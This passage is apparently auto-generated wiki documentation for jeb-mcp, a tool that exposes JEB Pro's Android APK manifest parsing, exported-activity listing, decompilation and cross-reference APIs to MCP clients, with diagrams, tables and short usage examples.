
**Parameters:**
| Parameter | Type | Description |
|-----------|------|-------------|
| `filepath` | `str` | Absolute path to the APK file |

**Returns:**
- `str`: The formatted manifest XML content
- `None`: If the file is not an APK or has no manifest

**Behavior:**
- Loads the APK using `getOrLoadApk()` if not already cached
- Returns cached result if manifest was previously retrieved for this APK
- Stores result in `apk_cached_data["manifest"]` for subsequent calls
- Uses JEB's `TextDocumentUtil.getText()` to format the manifest

**Example Usage:**
```python
manifest = get_manifest("/path/to/app.apk")
if manifest:
    # Parse XML to extract specific elements
    print(manifest)
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:406-432](), [jeb-mcp/src/jeb_mcp/server_generated.py:14-17]()

---

### get_all_exported_activities

Returns a list of all exported Activity class names from the APK manifest. An Activity is considered exported if it has `android:exported="true"` or lacks an explicit `exported` attribute but contains at least one `<intent-filter>`.

**Signature:**
```python
def get_all_exported_activities(filepath: str) -> list[str]
```

**Parameters:**
| Parameter | Type | Description |
|-----------|------|-------------|
| `filepath` | `str` | Absolute path to the APK file |

**Returns:**
- `list[str]`: Fully qualified class names of exported activities
- `[]`: Empty list if no exported activities found or on error

**Android Export Rules:**

The method follows Android's export semantics:

| Manifest Configuration | Result |
|------------------------|--------|
| `android:exported="true"` | **Exported** |
| `android:exported="false"` | Not exported (even with intent-filters) |
| No `exported` attribute + `<intent-filter>` present | **Exported** (implicit) |
| No `exported` attribute + No `<intent-filter>` | Not exported |

**Class Name Normalization:**

Activity names in the manifest can be specified in three forms, which this method normalizes to fully qualified names:

| Manifest Format | Example | Normalized Output |
|-----------------|---------|-------------------|
| Relative (starts with `.`) | `.MainActivity` | `com.example.app.MainActivity` |
| Simple (no dots) | `MainActivity` | Both `MainActivity` and `com.example.app.MainActivity` |
| Fully qualified | `com.example.app.MainActivity` | `com.example.app.MainActivity` |

**Caching:**
- Results are cached in `apk_cached_data["exported_activities"]`
- Cache is cleared when a new APK is loaded
- Subsequent calls for the same APK return cached results immediately

**Example Usage:**
```python
activities = get_all_exported_activities("/path/to/app.apk")
for activity in activities:
    print(f"Exported: {activity}")
    # Use with get_class_decompiled_code to analyze
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:435-507](), [jeb-mcp/src/jeb_mcp/server_generated.py:20-33]()

---

### get_exported_activities_count

Returns the number of exported activities in the APK. This is a convenience method that internally calls `get_all_exported_activities()` and returns the count.

**Signature:**
```python
def get_exported_activities_count(filepath: str) -> int
```

**Parameters:**
| Parameter | Type | Description |
|-----------|------|-------------|
| `filepath` | `str` | Absolute path to the APK file |

**Returns:**
- `int`: Number of exported activities

**Example Usage:**
```python
count = get_exported_activities_count("/path/to/app.apk")
print(f"Found {count} exported activities")
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:510-513](), [jeb-mcp/src/jeb_mcp/server_generated.py:36-49]()

---

### get_an_exported_activity_by_index

Retrieves a specific exported activity by its zero-based index in the list. Useful for iterative analysis when processing activities one at a time.

**Signature:**
```python
def get_an_exported_activity_by_index(filepath: str, index: int) -> str
```

**Parameters:**
| Parameter | Type | Description |
|-----------|------|-------------|
| `filepath` | `str` | Absolute path to the APK file |
| `index` | `int` | Zero-based index of the activity to retrieve |

**Returns:**
- `str`: Fully qualified class name of the activity at the specified index
- `None`: If index is out of bounds

**Example Usage:**
```python
# Process activities one at a time
count = get_exported_activities_count("/path/to/app.apk")
for i in range(count):
    activity = get_an_exported_activity_by_index("/path/to/app.apk", i)
    print(f"Activity {i}: {activity}")
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:516-522](), [jeb-mcp/src/jeb_mcp/server_generated.py:52-68]()

---

## Implementation Flow

### Manifest Retrieval Flow

```mermaid
sequenceDiagram
    participant Client as "MCP Client"
    participant FastMCP as "FastMCP Server"
    participant Plugin as "MCP.py @jsonrpc"
    participant Cache as "apk_cached_data"
    participant JEB as "JEB APIs"
    participant APK as "APK File"

    Client->>FastMCP: "get_manifest(filepath)"
    FastMCP->>Plugin: "JSON-RPC: get_manifest"
    Plugin->>Plugin: "getOrLoadApk(filepath)"
    
    alt "Manifest cached"
        Plugin->>Cache: "Check apk_cached_data['manifest']"
        Cache-->>Plugin: "Return cached text"
    else "Not cached"
        Plugin->>JEB: "apk.getManifest()"
        JEB->>APK: "Parse AndroidManifest.xml"
        APK-->>JEB: "IXmlUnit"
        JEB->>JEB: "getFormatter().getPresentation()"
        JEB->>JEB: "TextDocumentUtil.getText(doc)"
        JEB-->>Plugin: "Formatted XML text"
        Plugin->>Cache: "Store in apk_cached_data['manifest']"
    end
    
    Plugin-->>FastMCP: "Manifest text"
    FastMCP-->>Client: "String result"
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:406-432]()

---

### Exported Activity Discovery Flow

```mermaid
sequenceDiagram
    participant Client as "MCP Client"
    participant Plugin as "MCP.py @jsonrpc"
    participant Cache as "apk_cached_data"
    participant Parser as "ElementTree Parser"
    participant Normalize as "Normalization Logic"

    Client->>Plugin: "get_all_exported_activities(filepath)"
    
    alt "Activities cached"
        Plugin->>Cache: "Check apk_cached_data['exported_activities']"
        Cache-->>Plugin: "Return cached list"
    else "Not cached"
        Plugin->>Plugin: "get_manifest(filepath)"
        Plugin->>Parser: "ET.fromstring(manifest_text)"
        Parser-->>Plugin: "XML root element"
        
        Plugin->>Plugin: "Extract package name"
        Plugin->>Plugin: "Find <application> node"
        
        loop "For each <activity> element"
            Plugin->>Plugin: "Get android:name attribute"
            Plugin->>Plugin: "Get android:exported attribute"
            Plugin->>Plugin: "Check for <intent-filter> children"
            
            alt "exported='true' OR (exported=None AND has intent-filter)"
                Plugin->>Normalize: "Normalize activity name"
                
                alt "Name starts with '.'"
                    Normalize->>Normalize: "package + name"
                else "Name has no dots"
                    Normalize->>Normalize: "Add both name and package.name"
                else "Fully qualified"
                    Normalize->>Normalize: "Use as-is"
                end
                
                Normalize-->>Plugin: "Normalized name(s)"
            end
        end
        
        Plugin->>Cache: "Store in apk_cached_data['exported_activities']"
    end
    
    Plugin-->>Client: "List of activity names"
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:435-507]()

---

## Class Name Normalization Logic

The normalization algorithm handles Android's three activity name formats:

```mermaid
flowchart TD
    Start["Activity name from manifest"]
    GetPackage["Get package name from manifest"]
    CheckPrefix{"Starts with '.'?"}
    CheckDots{"Contains '.'?"}
    
    Relative["Prepend package name<br/>Result: package + name"]
    Simple["Add two variants:<br/>1. name<br/>2. package + '.' + name"]
    Qualified["Use as-is"]
    
    AddToSet["Add to normalized set"]
    End["Return normalized names"]
    
    Start --> GetPackage
    GetPackage --> CheckPrefix
    CheckPrefix -->|Yes| Relative
    CheckPrefix -->|No| CheckDots
    CheckDots -->|No| Simple
    CheckDots -->|Yes| Qualified
    
    Relative --> AddToSet
    Simple --> AddToSet
    Qualified --> AddToSet
    AddToSet --> End
```

**Normalization Examples:**

| Manifest Name | Package | Normalized Output |
|---------------|---------|-------------------|
| `.MainActivity` | `com.app` | `com.app.MainActivity` |
| `MainActivity` | `com.app` | `MainActivity`, `com.app.MainActivity` |
| `com.app.ui.LoginActivity` | `com.app` | `com.app.ui.LoginActivity` |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:494-504]()

---

## Caching Architecture

The manifest and activity methods utilize a global cache to optimize repeated queries:

```mermaid
graph TB
    subgraph "Global Cache (apk_cached_data)"
        ManifestCache["manifest: str"]
        ActivityCache["exported_activities: list[str]"]
    end
    
    subgraph "Cache Lifecycle"
        Load["APK Loaded via<br/>getOrLoadApk()"]
        Clear["apk_cached_data.clear()"]
        FirstCall["First method call"]
        CacheStore["Store result in cache"]
        SubsequentCall["Subsequent calls"]
        ReturnCached["Return cached data"]
    end
    
    subgraph "Artifact Queue"
        ArtifactQueue["artifactQueue (FIFO)"]
        MaxSize["MAX_OPENED_ARTIFACTS = 10"]
        Evict["Evict oldest artifact"]
    end
    
    Load --> Clear
    Clear --> FirstCall
    FirstCall --> CacheStore
    CacheStore --> ManifestCache
    CacheStore --> ActivityCache
    SubsequentCall --> ReturnCached
    ReturnCached --> ManifestCache
    ReturnCached --> ActivityCache
    
    Load --> ArtifactQueue
    ArtifactQueue --> MaxSize
    MaxSize -->|Queue full| Evict
    Evict --> Clear
```

**Cache Behavior:**

| Event | Action |
|-------|--------|
| New APK loaded | `apk_cached_data.clear()` called |
| First `get_manifest()` call | Result stored in cache |
| First `get_all_exported_activities()` call | Result stored in cache |
| Subsequent calls (same APK) | Return cached data immediately |
| Artifact queue full (10 APKs) | Oldest APK evicted, cache cleared |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:357-397](), [jeb-mcp/src/jeb_mcp/MCP.py:422-432](), [jeb-mcp/src/jeb_mcp/MCP.py:465-506]()

---

## XML Parsing and Error Handling

The implementation uses Python's `xml.etree.ElementTree` for manifest parsing with Android namespace handling:

```mermaid
graph LR
    subgraph "XML Parsing Pipeline"
        ManifestText["Manifest XML String"]
        Encode["Encode to UTF-8"]
        Parse["ET.fromstring()"]
        Root["XML Root Element"]
    end
    
    subgraph "Namespace Handling"
        NS["ANDROID_NS =<br/>'http://schemas.android.com/apk/res/android'"]
        Attrs["Attributes with {ANDROID_NS}name"]
    end
    
    subgraph "Error Cases"
        ParseError["XML Parse Error"]
        NoApp["No <application> node"]
        EmptyList["Return empty list"]
    end
    
    ManifestText --> Encode
    Encode --> Parse
    Parse --> Root
    Parse -->|Exception| ParseError
    Root --> NS
    NS --> Attrs
    Root --> NoApp
    ParseError --> EmptyList
    NoApp --> EmptyList
```

**Android Namespace Access:**

The implementation correctly handles Android's XML namespace for attributes:

```python
ANDROID_NS = "http://schemas.android.com/apk/res/android"
name = activity.attrib.get("{" + ANDROID_NS + "}name")
exported = activity.attrib.get("{" + ANDROID_NS + "}exported")
```

**Error Handling:**

| Error Condition | Behavior |
|----------------|----------|
| File not found | Exception raised by `getOrLoadApk()` |
| Not an APK file | Return `None` (manifest) or `[]` (activities) |
| XML parse error | Print error message, return `[]` |
| No `<application>` node | Return `[]` |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:458-472](), [jeb-mcp/src/jeb_mcp/MCP.py:474-507]()

---

## Integration with JEB APIs

The methods integrate with specific JEB Pro APIs for manifest access:

```mermaid
graph TB
    subgraph "Method Calls"
        GetManifest["get_manifest(filepath)"]
        GetActivities["get_all_exported_activities(filepath)"]
    end
    
    subgraph "JEB API Calls"
        GetOrLoad["getOrLoadApk(filepath)"]
        IApkUnit["IApkUnit instance"]
        GetManifestAPI["apk.getManifest()"]
        GetFormatter["manifest.getFormatter()"]
        GetPresentation["formatter.getPresentation(0)"]
        GetDocument["presentation.getDocument()"]
        GetText["TextDocumentUtil.getText(doc)"]
    end
    
    subgraph "Return Path"
        ManifestText["Formatted XML text"]
        XMLParse["Parse with ElementTree"]
        ActivityList["List of activities"]
    end
    
    GetManifest --> GetOrLoad
    GetActivities --> GetManifest
    GetOrLoad --> IApkUnit
    IApkUnit --> GetManifestAPI
    GetManifestAPI --> GetFormatter
    GetFormatter --> GetPresentation
    GetPresentation --> GetDocument
    GetDocument --> GetText
    GetText --> ManifestText
    ManifestText --> XMLParse
    XMLParse --> ActivityList
```

**JEB API Classes Used:**

| Class/Method | Purpose | Source Location |
|-------------|---------|-----------------|
| `IApkUnit` | Interface for APK units | [MCP.py:18]() |
| `IApkUnit.getManifest()` | Returns manifest unit | [MCP.py:425]() |
| `TextDocumentUtil.getText()` | Formats document as text | [MCP.py:17,429]() |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:8-20](), [jeb-mcp/src/jeb_mcp/MCP.py:425-429]()

---

## Usage Patterns

### Pattern 1: Discovery and Analysis

Discover all exported activities, then analyze each one:

```python
# Get all exported activities
activities = get_all_exported_activities("/path/to/app.apk")

# Analyze each activity
for activity in activities:
    # Convert class name to signature format (add L prefix and ; suffix)
    class_sig = f"L{activity.replace('.', '/')};"
    
    # Get decompiled code (see section 4.3)
    code = get_class_decompiled_code("/path/to/app.apk", class_sig)
    
    # Analyze the code...
```

### Pattern 2: Batch Processing by Index

Process activities one at a time to reduce memory usage:

```python
count = get_exported_activities_count("/path/to/app.apk")

for i in range(count):
    activity = get_an_exported_activity_by_index("/path/to/app.apk", i)
    print(f"Processing {i+1}/{count}: {activity}")
    # Analyze activity...
```

### Pattern 3: Manifest Search

Extract specific information from the manifest:

```python
from xml.etree import ElementTree as ET

manifest = get_manifest("/path/to/app.apk")
root = ET.fromstring(manifest)

# Find all permissions
for permission in root.findall(".//uses-permission"):
    print(permission.attrib)
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:435-522](), [jeb-mcp/src/jeb_mcp/server_generated.py:14-68]()

---

# Page: Code Decompilation

# Code Decompilation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This page documents the two primary decompilation methods exposed by jebmcp: `get_method_decompiled_code` and `get_class_decompiled_code`. These methods retrieve Java source code from compiled Android DEX bytecode by leveraging JEB Pro's built-in decompiler.

For information about analyzing code structure (callers, overrides, hierarchies), see [Code Analysis and Navigation](#4.4). For information about retrieving class members without decompilation, see [Class Introspection](#4.5). For details on the signature format used by these methods, see [Signature Format Reference](#4.7).

## Overview

The decompilation API provides two granularity levels for retrieving decompiled code:

| Method | Scope | Use Case |
|--------|-------|----------|
| `get_method_decompiled_code` | Single method | Focused analysis of specific method logic |
| `get_class_decompiled_code` | Entire class | Understanding complete class structure including fields, nested classes, and all methods |

Both methods require:
- **Absolute APK file path**: The full path to the target APK file
- **Java-style internal signature**: Fully-qualified signatures in DEX format (e.g., `Lcom/example/Foo;`)
- **Active JEB plugin**: The MCP.py plugin must be running in JEB Pro

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:525-594](), [jeb-mcp/src/jeb_mcp/server_generated.py:71-117]()

## Decompilation Architecture

```mermaid
graph TB
    subgraph "Client Request"
        Client["MCP Client"]
        Tool["@mcp.tool decorator"]
    end
    
    subgraph "FastMCP Server"
        GenMethod["get_method_decompiled_code<br/>or<br/>get_class_decompiled_code"]
        JSONRPC["make_jsonrpc_request"]
    end
    
    subgraph "JEB Plugin (MCP.py)"
        Handler["@jsonrpc decorated function"]
        LoadAPK["getOrLoadApk(filepath)"]
        GetDex["apk.getDex()"]
        GetEntity["codeUnit.getMethod()<br/>or<br/>codeUnit.getClass()"]
        GetDecomp["DecompilerHelper.getDecompiler()"]
        DoDecomp["decomp.decompileMethod()<br/>or<br/>decomp.decompileClass()"]
        GetText["decomp.getDecompiledMethodText()<br/>or<br/>decomp.getDecompiledClassText()"]
    end
    
    subgraph "JEB Core APIs"
        IApkUnit["IApkUnit"]
        IDexUnit["IDexUnit"]
        IMethod["IMethod"]
        IClass["IClass"]
        Decompiler["IDecompiler"]
    end
    
    Client -->|"filepath + signature"| Tool
    Tool --> GenMethod
    GenMethod --> JSONRPC
    JSONRPC -->|HTTP POST| Handler
    Handler --> LoadAPK
    LoadAPK --> GetDex
    GetDex --> GetEntity
    GetEntity --> GetDecomp
    GetDecomp --> DoDecomp
    DoDecomp --> GetText
    GetText -->|"Java source code"| Handler
    Handler -->|JSON-RPC response| JSONRPC
    JSONRPC --> Tool
    Tool --> Client
    
    LoadAPK -.->|uses| IApkUnit
    GetDex -.->|returns| IDexUnit
    GetEntity -.->|returns| IMethod
    GetEntity -.->|returns| IClass
    GetDecomp -.->|returns| Decompiler
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:525-594](), [jeb-mcp/src/jeb_mcp/server_generated.py:71-117]()

## Method Decompilation

### Function Signature

**FastMCP Tool**: `get_method_decompiled_code`

**Parameters**:
- `filepath` (str): Absolute path to the APK file
- `method_signature` (str): Fully-qualified method signature in DEX format

**Returns**: `str` - Decompiled Java source code for the method, or `None` if the method cannot be found or decompiled

**Example Signature**: `Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V`

Sources: [jeb-mcp/src/jeb_mcp/server_generated.py:71-93]()

### Implementation Details

The method decompilation process follows these steps:

1. **APK Loading**: Calls `getOrLoadApk(filepath)` to retrieve or load the APK artifact [jeb-mcp/src/jeb_mcp/MCP.py:538]()
2. **DEX Retrieval**: Obtains the `IDexUnit` via `apk.getDex()` [jeb-mcp/src/jeb_mcp/MCP.py:542]()
3. **Method Lookup**: Locates the method using `codeUnit.getMethod(method_signature)` [jeb-mcp/src/jeb_mcp/MCP.py:543]()
4. **Decompiler Acquisition**: Gets the decompiler instance via `DecompilerHelper.getDecompiler(codeUnit)` [jeb-mcp/src/jeb_mcp/MCP.py:544]()
5. **Decompilation**: Triggers decompilation with `decomp.decompileMethod(method.getSignature())` [jeb-mcp/src/jeb_mcp/MCP.py:553]()
6. **Text Extraction**: Retrieves source code via `decomp.getDecompiledMethodText(method.getSignature())` [jeb-mcp/src/jeb_mcp/MCP.py:557]()

```mermaid
sequenceDiagram
    participant Client
    participant JSONRPC as "JSON-RPC Handler"
    participant APK as "getOrLoadApk"
    participant DEX as "IDexUnit"
    participant Method as "IMethod"
    participant Decomp as "DecompilerHelper"
    
    Client->>JSONRPC: get_method_decompiled_code(filepath, signature)
    JSONRPC->>APK: getOrLoadApk(filepath)
    APK-->>JSONRPC: IApkUnit
    JSONRPC->>DEX: apk.getDex()
    DEX-->>JSONRPC: IDexUnit
    JSONRPC->>Method: codeUnit.getMethod(signature)
    Method-->>JSONRPC: IMethod or None
    alt Method not found
        JSONRPC-->>Client: None (with error message)
    else Method found
        JSONRPC->>Decomp: DecompilerHelper.getDecompiler(codeUnit)
        Decomp-->>JSONRPC: IDecompiler
        JSONRPC->>Decomp: decomp.decompileMethod(signature)
        Decomp-->>JSONRPC: boolean success
        alt Decompilation failed
            JSONRPC-->>Client: None
        else Decompilation succeeded
            JSONRPC->>Decomp: decomp.getDecompiledMethodText(signature)
            Decomp-->>JSONRPC: Java source string
            JSONRPC-->>Client: Java source string
        end
    end
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:525-558]()

### Error Conditions

The method returns `None` in the following scenarios:

| Condition | Detection Point | Logged Message |
|-----------|----------------|----------------|
| Missing parameters | [MCP.py:535-536]() | Silent return |
| APK not loaded | [MCP.py:539-540]() | Silent return |
| Method not found | [MCP.py:549-551]() | `[MCP] Class not found: <signature>` |
| No decompiler available | [MCP.py:545-547]() | `Cannot acquire decompiler for unit: <unit>` |
| Decompilation failure | [MCP.py:553-555]() | `Failed decompiling method` |

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:525-558]()

## Class Decompilation

### Function Signature

**FastMCP Tool**: `get_class_decompiled_code`

**Parameters**:
- `filepath` (str): Absolute path to the APK file
- `class_signature` (str): Fully-qualified class signature in DEX format

**Returns**: `str` - Decompiled Java source code for the entire class, or `None` if the class cannot be found or decompiled

**Example Signature**: `Lcom/example/MainActivity;`

Sources: [jeb-mcp/src/jeb_mcp/server_generated.py:96-117]()

### Implementation Details

The class decompilation process mirrors method decompilation but operates at class scope:

1. **APK Loading**: Calls `getOrLoadApk(filepath)` [jeb-mcp/src/jeb_mcp/MCP.py:574]()
2. **DEX Retrieval**: Obtains the `IDexUnit` via `apk.getDex()` [jeb-mcp/src/jeb_mcp/MCP.py:578]()
3. **Class Lookup**: Locates the class using `codeUnit.getClass(class_signature)` [jeb-mcp/src/jeb_mcp/MCP.py:579]()
4. **Decompiler Acquisition**: Gets the decompiler instance via `DecompilerHelper.getDecompiler(codeUnit)` [jeb-mcp/src/jeb_mcp/MCP.py:584]()
5. **Decompilation**: Triggers decompilation with `decomp.decompileClass(clazz.getSignature())` [jeb-mcp/src/jeb_mcp/MCP.py:589]()
6. **Text Extraction**: Retrieves source code via `decomp.getDecompiledClassText(clazz.getSignature())` [jeb-mcp/src/jeb_mcp/MCP.py:593]()

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:561-594]()

### Decompiled Class Contents

When decompiling a class, the returned source code includes:

- **Package declaration**: The package the class belongs to
- **Import statements**: All required imports
- **Class modifiers**: `public`, `abstract`, `final`, etc.
- **Class declaration**: Including superclass and implemented interfaces
- **Field declarations**: All instance and static fields
- **Method implementations**: All methods including constructors
- **Nested classes**: Inner classes and anonymous classes
- **Annotations**: Class and member annotations

### Error Conditions

The method returns `None` in the following scenarios:

| Condition | Detection Point | Logged Message |
|-----------|----------------|----------------|
| Missing parameters | [MCP.py:571-572]() | Silent return |
| APK not loaded | [MCP.py:575-576]() | Silent return |
| Class not found | [MCP.py:580-582]() | `[MCP] Class not found: <signature>` |
| No decompiler available | [MCP.py:585-587]() | `Cannot acquire decompiler for unit: <unit>` |
| Decompilation failure | [MCP.py:589-591]() | `Failed decompiling class: <signature>` |

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:561-594]()

## Signature Format Requirements

Both decompilation methods require signatures in **Java-style internal address format** as used by DEX files. This is JEB's native addressing scheme for DEX units.

### Format Specifications

| Entity Type | Format | Example |
|-------------|--------|---------|
| Package | `Lpackage/path/` | `Lcom/example/app/` |
| Class/Type | `Lpackage/path/ClassName;` | `Lcom/example/MainActivity;` |
| Method | `Lclass;->methodName(params)returnType` | `Lcom/example/Foo;->bar(I[JLjava/lang/String;)V` |
| Field | `Lclass;->fieldName:type` | `Lcom/example/Foo;->flag1:Z` |

### Signature Components

```mermaid
graph LR
    subgraph "Class Signature: Lcom/example/MainActivity;"
        L1["L"] -->|prefix| PKG1["com/example/"]
        PKG1 --> CLS1["MainActivity"]
        CLS1 --> SEMI1[";"]
    end
    
    subgraph "Method Signature: Lcom/example/Foo;->bar(ILjava/lang/String;)V"
        L2["L"] -->|class prefix| PKG2["com/example/"]
        PKG2 --> CLS2["Foo"]
        CLS2 --> SEMI2[";"]
        SEMI2 --> ARROW["->"]
        ARROW --> MNAME["bar"]
        MNAME --> PARAMS["(ILjava/lang/String;)"]
        PARAMS --> RET["V"]
    end
```

### Type Descriptors

The following type descriptors are used in method and field signatures:

| Descriptor | Java Type |
|------------|-----------|
| `V` | void |
| `Z` | boolean |
| `B` | byte |
| `S` | short |
| `C` | char |
| `I` | int |
| `J` | long |
| `F` | float |
| `D` | double |
| `Lpackage/Class;` | Reference type |
| `[type` | Array (e.g., `[I` = int[], `[[D` = double[][]) |

**Method Parameter Format**: Parameters are enclosed in parentheses with no separators: `(ILjava/lang/String;[Z)` means `(int, String, boolean[])`

**Important**: Class signatures for decompilation must include the trailing semicolon (`;`). Method and field signatures follow the exact format shown above.

For a complete reference on signature formats used throughout the API, see [Signature Format Reference](#4.7).

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:528-533](), [jeb-mcp/src/jeb_mcp/MCP.py:564-569](), [jeb-mcp/src/jeb_mcp/server_generated.py:80-86](), [jeb-mcp/src/jeb_mcp/server_generated.py:104-109]()

## JEB Core Integration

### DecompilerHelper

The decompilation functionality relies on JEB's `DecompilerHelper` class, which provides a unified interface for accessing decompilers across different code units.

```mermaid
graph TB
    CodeUnit["IDexUnit<br/>(Code Unit)"]
    Helper["DecompilerHelper.getDecompiler(codeUnit)"]
    Decomp["IDecompiler Instance"]
    
    DecompMethod["decompileMethod(signature)"]
    DecompClass["decompileClass(signature)"]
    GetMethodText["getDecompiledMethodText(signature)"]
    GetClassText["getDecompiledClassText(signature)"]
    
    CodeUnit --> Helper
    Helper --> Decomp
    Decomp --> DecompMethod
    Decomp --> DecompClass
    DecompMethod --> GetMethodText
    DecompClass --> GetClassText
    
    GetMethodText -.->|returns| MethodSource["Java Method Source"]
    GetClassText -.->|returns| ClassSource["Java Class Source"]
```

The `DecompilerHelper.getDecompiler()` method automatically selects the appropriate decompiler for the given code unit. For DEX units, this returns JEB's optimized Java decompiler.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:544-545](), [jeb-mcp/src/jeb_mcp/MCP.py:584-585]()

### Caching and Performance

Decompilation results are **not cached** at the jebmcp level. Each call to `get_method_decompiled_code` or `get_class_decompiled_code` triggers a fresh decompilation via JEB's APIs. However:

- **APK artifacts are cached**: The `getOrLoadApk` function maintains a FIFO queue of up to 10 loaded APKs [jeb-mcp/src/jeb_mcp/MCP.py:355](), avoiding repeated APK loading
- **JEB internal caching**: JEB Pro may cache decompilation results internally at the project level
- **Repeated decompilation**: Calling the same method multiple times will reload from JEB's internal state if available

For details on APK artifact management, see [APK Artifact Management](#2.3).

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:361-403]()

## Usage Examples

### Decompiling a Method

To retrieve the decompiled code for the `onCreate` method in `MainActivity`:

```python
# From an MCP client
filepath = "/path/to/app.apk"
method_sig = "Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V"

decompiled = get_method_decompiled_code(filepath, method_sig)
# Returns:
# protected void onCreate(Bundle savedInstanceState) {
#     super.onCreate(savedInstanceState);
#     setContentView(2130903040);
#     ...
# }
```

### Decompiling an Entire Class

To retrieve the complete decompiled class including all methods and fields:

```python
# From an MCP client
filepath = "/path/to/app.apk"
class_sig = "Lcom/example/MainActivity;"

decompiled = get_class_decompiled_code(filepath, class_sig)
# Returns complete class source:
# package com.example;
# 
# import android.app.Activity;
# import android.os.Bundle;
# 
# public class MainActivity extends Activity {
#     private String userName;
#     
#     protected void onCreate(Bundle savedInstanceState) { ... }
#     private void initializeUI() { ... }
# }
```

### Handling Inner Classes

Inner classes use the `$` separator in their signatures:

```python
# Outer class
outer_sig = "Lcom/example/MainActivity;"

# Named inner class
inner_sig = "Lcom/example/MainActivity$InnerHelper;"

# Anonymous inner class (numbered)
anon_sig = "Lcom/example/MainActivity$1;"

# Each can be decompiled independently
outer_code = get_class_decompiled_code(filepath, outer_sig)
inner_code = get_class_decompiled_code(filepath, inner_sig)
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:525-594](), [jeb-mcp/src/jeb_mcp/server_generated.py:71-117]()

## Differences from Other Methods

The decompilation methods are distinct from introspection methods:

| Method | Returns | Use Case |
|--------|---------|----------|
| `get_method_decompiled_code` | Java source code string | Understanding implementation logic |
| `get_class_decompiled_code` | Java source code string | Full class context and structure |
| `get_class_methods` | List of method signatures | Finding available methods |
| `get_class_fields` | List of field signatures | Finding available fields |

The introspection methods (documented in [Class Introspection](#4.5)) return **signatures** for querying, while decompilation methods return **source code** for analysis.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:525-594](), [jeb-mcp/src/jeb_mcp/MCP.py:697-740]()

---

# Page: Code Analysis and Navigation

# Code Analysis and Navigation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This document covers the API methods for analyzing code relationships and structure within Android APK files. These methods enable navigation through call graphs, method overrides, and class hierarchies.

**Scope**: This page documents the four analysis and navigation methods: `get_method_callers`, `get_method_overrides`, `get_superclass`, and `get_interfaces`. For decompilation methods, see [Code Decompilation](#4.3). For class structure introspection (methods and fields), see [Class Introspection](#4.5). For signature format requirements, see [Signature Format Reference](#4.7).

---

## Overview

The system provides four methods for analyzing code relationships:

| Method | Purpose | Return Type |
|--------|---------|-------------|
| `get_method_callers` | Find all code locations that call a specific method | `list[(str, str)]` |
| `get_method_overrides` | Find all subclass implementations that override a method | `list[(str, str)]` |
| `get_superclass` | Get the parent class of a given class | `str` |
| `get_interfaces` | Get all interfaces implemented by a given class | `list[str]` |

These methods leverage JEB Pro's built-in code analysis capabilities to provide cross-reference information and class hierarchy data.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:597-694](), [jeb-mcp/src/jeb_mcp/server_generated.py:120-179]()

---

## Cross-Reference Analysis: Method Callers

### Method Signature

```python
get_method_callers(
    filepath: str,
    method_signature: str
) -> list[(str, str)]
```

**Parameters**:
- `filepath`: Absolute path to the APK file
- `method_signature`: Fully-qualified method signature (e.g., `Lcom/abc/Foo;->bar(I[JLjava/Lang/String;)V`)

**Returns**: List of tuples containing `(address, detail)` pairs representing each caller location

### Implementation Architecture

```mermaid
graph TB
    Tool["get_method_callers<br/>(server_generated.py:120)"]
    JSONRPC["JSON-RPC Request<br/>to localhost:16161"]
    Plugin["@jsonrpc method<br/>(MCP.py:598)"]
    GetApk["getOrLoadApk()<br/>Load APK if needed"]
    GetDex["apk.getDex()<br/>Get IDexUnit"]
    GetMethod["codeUnit.getMethod()<br/>Get IMethod"]
    ActionData["ActionXrefsData<br/>(JEB API)"]
    ActionCtx["ActionContext<br/>(Actions.QUERY_XREFS)"]
    PrepExec["codeUnit.prepareExecution()"]
    Results["actionXrefsData.getAddresses()<br/>actionXrefsData.getDetails()"]
    
    Tool --> JSONRPC
    JSONRPC --> Plugin
    Plugin --> GetApk
    GetApk --> GetDex
    GetDex --> GetMethod
    GetMethod --> ActionData
    ActionData --> ActionCtx
    ActionCtx --> PrepExec
    PrepExec --> Results
```

**Diagram**: Flow of get_method_callers execution from tool call to result extraction

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:597-627]()

### JEB API Integration

The implementation uses JEB's action-based query system:

1. **ActionXrefsData**: Data structure to hold cross-reference results [jeb-mcp/src/jeb_mcp/MCP.py:615]()
2. **ActionContext**: Created with `Actions.QUERY_XREFS` action type [jeb-mcp/src/jeb_mcp/MCP.py:616-618]()
3. **prepareExecution**: JEB method that populates the ActionXrefsData [jeb-mcp/src/jeb_mcp/MCP.py:619]()

```mermaid
sequenceDiagram
    participant Client
    participant Plugin as "MCP Plugin"
    participant JEB as "JEB Core APIs"
    participant APK as "Loaded APK"
    
